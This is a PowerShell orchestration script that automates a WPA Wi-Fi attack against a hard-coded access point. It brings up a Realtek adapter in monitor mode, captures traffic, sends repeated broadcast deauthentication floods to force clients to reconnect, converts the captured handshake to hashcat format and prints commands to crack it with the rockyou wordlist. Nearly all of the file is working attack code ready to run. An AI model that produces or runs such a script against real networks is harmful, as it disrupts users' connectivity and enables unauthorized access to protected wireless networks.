# End-to-end orchestrator: bringup -> capture -> deauth -> convert -> crack hint.
# ASCII only (Windows PowerShell 5.1 reads .ps1 as ANSI).
#
# Run:  .\attack.cmd            (wrapper bypasses execution policy)
#   or: powershell -NoProfile -ExecutionPolicy Bypass -File .\attack.ps1

param(
  [string]$Bssid   = '50:4F:3B:0B:6D:0E',
  [int]   $Channel = 1,
  [int]   $Seconds = 90,
  [string]$Root    = 'C:\llmProj\WifiIn',
  [string]$Exe     = 'C:\llmProj\WifiIn\artifacts\wifiin3-arm64\wifiin.exe'
)

$ErrorActionPreference = 'Continue'

$tables = Join-Path $Root 'wifiin\tables'
$fw     = Join-Path $Root 'firmware\rtl8188eufw.bin'
$tag    = ($Bssid -replace ':', '')
$pcap   = Join-Path $Root "cap-$tag.pcap"
$py     = 'C:\Users\ubs\AppData\Local\Programs\Python\Python315-arm64\python.exe'

foreach ($p in @($Exe, $fw)) {
  if (-not (Test-Path $p)) { Write-Host "[!] missing: $p" -ForegroundColor Red; exit 1 }
}

$dev = Get-PnpDevice -PresentOnly -ErrorAction SilentlyContinue |
       Where-Object InstanceId -like '*VID_0BDA&PID_8179*'
if (-not $dev) { Write-Host "[!] adapter not on bus - replug it first" -ForegroundColor Yellow; exit 1 }
if ($dev.Status -ne 'OK') {
  Write-Host "[*] status $($dev.Status), restarting device"
  pnputil /restart-device 'USB\VID_0BDA&PID_8179\00E04C8188FF' | Out-Null
  Start-Sleep 3
}

Write-Host "[1/4] bringup channel $Channel"
& $Exe bringup $tables $fw $Channel
if ($LASTEXITCODE -ne 0) { Write-Host "[!] bringup failed" -ForegroundColor Red; exit 2 }

Write-Host "[2/4] capture $Seconds s -> $pcap"
$cap = Start-Job -ScriptBlock {
  param($exe, $out, $sec)
  & $exe mon $out $sec
} -ArgumentList $Exe, $pcap, $Seconds
Start-Sleep 3

Write-Host "[3/4] deauth flood (force client reassociation)"
for ($i = 0; $i -lt 20; $i++) {
  & $Exe deauth $Bssid 'FF:FF:FF:FF:FF:FF' 8 | Out-Null
  Start-Sleep -Milliseconds 500
}

Wait-Job $cap | Out-Null
Receive-Job $cap | Out-Null
Remove-Job $cap -Force

if (-not (Test-Path $pcap)) { Write-Host "[!] no pcap produced" -ForegroundColor Red; exit 3 }
Write-Host ("[3/4] pcap size " + (Get-Item $pcap).Length + " bytes")

Write-Host "[4/4] convert to hashcat 22000"
& $py (Join-Path $Root 'tools\handshake_to_22000.py') $pcap ($pcap -replace '\.pcap$', '.22000')

$h = $pcap -replace '\.pcap$', '.22000'
if (Test-Path $h) {
  Write-Host "[+] handshake extracted: $h" -ForegroundColor Green
  Write-Host "    crack: $py tools\wpa_verify.py `"$h`" --dict rockyou.txt"
  Write-Host "    or:    hashcat -m 22000 `"$h`" rockyou.txt"
} else {
  Write-Host "[!] no M1+M2 pair captured; raise -Seconds and retry" -ForegroundColor Yellow
}